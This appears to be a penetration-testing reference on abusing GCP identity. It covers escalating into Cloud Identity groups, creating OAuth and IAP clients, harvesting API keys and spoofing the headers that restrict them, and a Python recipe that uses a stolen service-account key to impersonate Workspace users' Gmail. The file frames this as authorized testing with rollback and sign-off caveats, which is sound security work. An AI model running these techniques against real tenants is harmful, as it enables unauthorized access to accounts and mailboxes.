
# Cloud GCP Identity Abuse — Cloud Identity, OAuth/IAP, API Keys, Domain-Wide Delegation

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope/ROE and severity caveats: see `cloud-gcp-methodology`. File-specific: many
techniques are irreversible/noisy (creating SA keys, rewriting IAM at project/
folder/org scope, disabling Org Policy guardrails, destroying KMS/Secret versions,
DWD impersonation) — note exact rollback. Cloud Audit Logs record Admin Activity
by default and can't be disabled for most services — assume everything mutating is
attributable; read-only enum and `testIamPermissions` first.

## Scope

- **Identity abuse** — Cloud Identity group self-add/OWNER escalation, OAuth client/IAP (`clientauthconfig.brands`/`clients`), Workload Identity Federation over-trust (wildcard GitHub OIDC), API Keys (standard vs authorization key, `apikeys.keys.*`, Referer/bundle/package restriction bypass, OSINT regex harvest, origin-project fingerprinting), Service Usage `services.enable`/`use` to reach admin/cloudidentity APIs.

## Cloud Identity — Group Membership Abuse

Cloud Identity groups are frequently bound to IAM roles — landing in or
elevating within one can be a direct privilege grant.

**Add yourself to a misconfigured group:**

```bash
gcloud identity groups memberships add --group-email <group> --member-email <you> [--roles OWNER]
# Omitting --roles defaults to MEMBER
```

**Escalate your role within a group you already belong to:**

```bash
gcloud identity groups memberships describe --member-email <you> --group-email <group>
gcloud identity groups memberships modify-membership-roles \
  --group-email <group> --member-email <you> --add-roles=OWNER
```

Default suggested-but-not-enforced privileged groups to check membership of:
`gcp-organization-admins` (full org control), `gcp-security-admins`,
`gcp-network-admins`, `gcp-billing-admins`, `gcp-secrets-admin` — verify
against the live IAM config.

## Principal Existence by a Policy Binding

Submit a candidate address to a project you control with the *wrong* principal-type prefix and read the
validation error. It is a write call against that project:

```bash
# Testing a candidate USER as if it were a service account
gcloud projects add-iam-policy-binding <your-project> \
  --member='serviceAccount:candidate@target.com' --role='roles/viewer'
# "does not exist"                -> not a recognized principal
# "is of type \"user\"..."        -> exists as a user

# Same trick in reverse for a candidate service account
gcloud projects add-iam-policy-binding <your-project> \
  --member='user:<candidate-sa>@<proj>.iam.gserviceaccount.com' --role='roles/viewer'
```

## OAuth Client / IAP Configuration Abuse

Creating an OAuth "brand" (consent screen identity) and client lets a
principal programmatically provision IAP-protected OAuth clients — useful
for building attacker-controlled OAuth consent flows that blend into a
legitimate project's identity.

Required permissions: `clientauthconfig.brands.{list,create,get}`,
`clientauthconfig.clients.{create,listWithSecrets,getWithSecret,delete,update}`.

```bash
gcloud iap oauth-brands list
gcloud iap oauth-brands create --application_title=<title> --support_email=<email>
gcloud iap oauth-clients create projects/<PROJECT_NUMBER>/brands/<BRAND-ID> --display_name=<name>
```

## API Keys

A **standard API key** is an encrypted string associating requests with a
project for quota/billing — it **does not authenticate a principal** and
cannot satisfy IAM checks requiring an authenticated caller. It can only be
used with APIs that accept API keys. An **authorization key**, bound to a service
account, is the exception (below).

### Keys that are a service account

**Assumption:** an `AIza...` string is a project label, not a credential. **Signal:** a key in a
client bundle, CI variable or repository of a Vertex AI (`aiplatform.googleapis.com`) or Gemini
(`generativelanguage.googleapis.com`) application. **Where:** `gcloud services api-keys
describe` shows the bound service account and API restrictions. **Gate:**
`constraints/iam.managed.disableServiceAccountApiKeyCreation` blocks binding by default, except
for the Gemini API; creating a bound key also needs `roles/serviceusage.apiKeysAdmin`,
`roles/iam.serviceAccountUser` and `roles/iam.serviceAccountApiKeyBindingAdmin`. **Test** (the
key alone, one read):

```bash
curl -H "x-goog-api-key: $KEY" \
  "https://<LOCATION>-aiplatform.googleapis.com/v1/projects/<PROJECT>/locations/<LOCATION>/endpoints"
```

**Proof:** a result, or a `403` naming an IAM permission: the call ran as a principal, which a
standard key does not carry. **Not it:** a standard Firebase or Maps key, or a bound key whose API
restriction excludes the call. Google documents bound keys for this API but shows none on this
method: a refusal of API keys as such clears nothing.
**Siblings:** bound keys have their own constraint, apart from the one on SA key files; their
use does not show in service-account usage metrics, so check for them as persistence.

### Enumeration and restrictions

```bash
gcloud services api-keys list
gcloud services api-keys describe <key-uuid>
gcloud services api-keys list --show-deleted        # restorable within 30 days
```

Keys can carry **client restrictions** (website, IP, Android app, iOS app)
and **API restrictions** (limit to specific services) — always check
`describe` output for these before assuming a found key is usable as-is.

### Creation / listing (`serviceusage`/`apikeys` permission split)

Key creation/listing uses `apikeys.keys.create`, `apikeys.keys.list`, and
`apikeys.keys.getKeyString` — `getKeyString` is required to retrieve the key
value (`list` alone does not return key strings):

**`serviceusage.services.enable`** + **`serviceusage.services.use`** — lets
a principal enable arbitrary APIs/services in a project and use it for
quota/billing. Combined with sufficient Workspace-side permission, this can
enable `admin.googleapis.com`/`cloudidentity.googleapis.com` to attempt
Workspace enumeration (see `references/iam-enumeration-primer.md` § Workspace user/group enumeration (from a project)) — enabling an API alone
does **not** satisfy the API's own separate Workspace authorization
requirements. Enabling them changes the project:

```bash
gcloud services enable admin.googleapis.com
gcloud services enable cloudidentity.googleapis.com
```

### Unauthenticated enumeration and abuse

**OSINT harvesting** — Google API keys follow the regex
`AIza[0-9A-Za-z_-]{35}`; search source dumps, mobile app binaries, and
GitHub code search for it.

**Identify the owning project from a bare key** (no auth needed):

```bash
curl -s "https://identitytoolkit.googleapis.com/v1/projects?key=<api-key>"
# Disabled-API error response leaks the backing project number

# Or, with lookup permission:
gcloud services api-keys lookup <api-key>
```

**Discovery-document-driven API recon** — discovery documents are a
machine-readable attack-surface map (resources, methods, params, schemas):

```bash
curl -s 'https://serviceusage.googleapis.com/$discovery/rest?key=<api-key>'
curl -s 'https://serviceusage.googleapis.com/$discovery/rest?labels=GOOGLE_INTERNAL&key=<api-key>'
```
A **JSON 404** (`Method not found.`) vs an **HTML 404** distinguishes "method
exists, key's project lacks a visibility label" from "method genuinely
doesn't exist" — useful for finding internal/admin APIs accidentally
reachable with a public key.

**Key-ownership fingerprinting at scale** — call an API deliberately not
enabled for the key; Google's error commonly leaks the backing project
number, letting you cluster many harvested keys by owning project.

**Handle restrictions before discarding a key** — replay with matching
context headers instead of assuming a restricted key is dead:

```bash
curl -H 'X-Goog-Api-Key: <key>' -H 'Referer: https://target.google.com' <url>          # browser-restricted
curl -H 'X-Goog-Api-Key: <key>' -H 'X-Ios-Bundle-Identifier: <bundle-id>' <url>          # iOS-restricted
curl -H 'X-Goog-Api-Key: <key>' -H 'X-Android-Package: <pkg>' -H 'X-Android-Cert: <sha1>' <url>  # Android-restricted
```
Server-IP restrictions generally cannot be bypassed remotely.

**IDOR pattern to watch for** — internal/admin APIs that accept a
victim-controlled identifier and only validate that *a* usable API key was
supplied, never whether the caller is authorized for *that specific
object*. Confirm cross-user data access before treating bare enumeration as
a finding.

## Service Usage

The two load-
bearing permissions are **`serviceusage.services.enable`** (turn an API on
for the project) and **`serviceusage.services.use`** (use the project for
quota/billing against an enabled API). Together they're the gate for
reaching almost every other service-specific attack surface in this family
from a project with otherwise-narrow grants — always check for these first
when scoping what a compromised identity can reach.

## Domain-Wide Delegation

Domain-Wide Delegation (DWD) lets a **GCP service account** (or a Workspace
Marketplace app) act **on behalf of any user in the Workspace domain**,
across whatever OAuth scopes a Workspace super-admin authorized for that
SA's OAuth client ID (see
`references/workspace-pivoting-persistence.md` for the abuse patterns targeting Workspace data
once you have leverage here).

**Under the hood**, four steps turn a service-account private key into
access to arbitrary Workspace-user data:

1. The holder of the SA's private key signs a **JWT** whose claims name the
   SA, the requested OAuth scopes, token audience/lifetime, and — critically
   — the **Workspace user to impersonate** (the `sub` claim).
2. That signed JWT is sent as a bearer assertion to Google's OAuth 2.0
   token endpoint.
3. If the SA's OAuth client ID has been authorized for those scopes in the
   Workspace Admin Console (`admin.google.com` → Security → API Controls →
   Domain-wide Delegation), Google returns a normal bearer access token
   scoped to the impersonated user.
4. That access token is used exactly like any other OAuth token against
   Google Workspace APIs (Gmail, Drive, Calendar, Admin SDK, ...) — the API
   only sees "this token acts as `victim@domain.com`," not that it was
   minted via delegation.

**Operator-provisioned:** default Exegol FULL Python lacks `google.oauth2`.
Check `python3 -c "import google.oauth2.service_account"` with the assigned
interpreter; if missing, hand back `google-auth` and that interpreter.
**Operator-only recipe — workers do not run:** `pip install google-auth`
in an isolated environment before the run (core.md §5).

```python
# Operator-provisioned google-auth; check import google.oauth2.service_account.
# If missing, hand back the library/interpreter prerequisite; workers never install.
from google.oauth2 import service_account

SCOPES = ["https://www.googleapis.com/auth/gmail.readonly"]
creds = service_account.Credentials.from_service_account_file(
    "/tmp/stolen-sa-key.json", scopes=SCOPES
).with_subject("victim@target-workspace.com")   # impersonated user
creds.refresh(google.auth.transport.requests.Request())
print(creds.token)   # bearer token, acts as victim@target-workspace.com
```

A private key (`iam.serviceAccountKeys.create`) or impersonation rights
(`iam.serviceAccounts.getAccessToken`/`signBlob`/`signJwt`) over *any*
DWD-authorized SA is a skeleton key for **every user in the domain** within
the authorized scopes — no per-user consent or MFA. Demonstrating it
(impersonating even one real mailbox) requires explicit client sign-off;
scope the demonstration to the narrowest scope/account that proves the point.

**Enumeration**: DWD-authorized client IDs and their granted scopes are
only visible from the Workspace Admin Console (super-admin required) — from
the GCP side, `iam.service-accounts.describe` shows whether
`--display-name`/metadata hints at DWD usage, but the authoritative list of
what's authorized lives in Workspace, not IAM.

## Next steps

- Sibling surfaces → `references/kms-secrets.md`, `references/iam-privesc-orgpolicy.md`
- Broader cross-service chaining: see `references/iam-privesc-orgpolicy.md`'s Next steps.
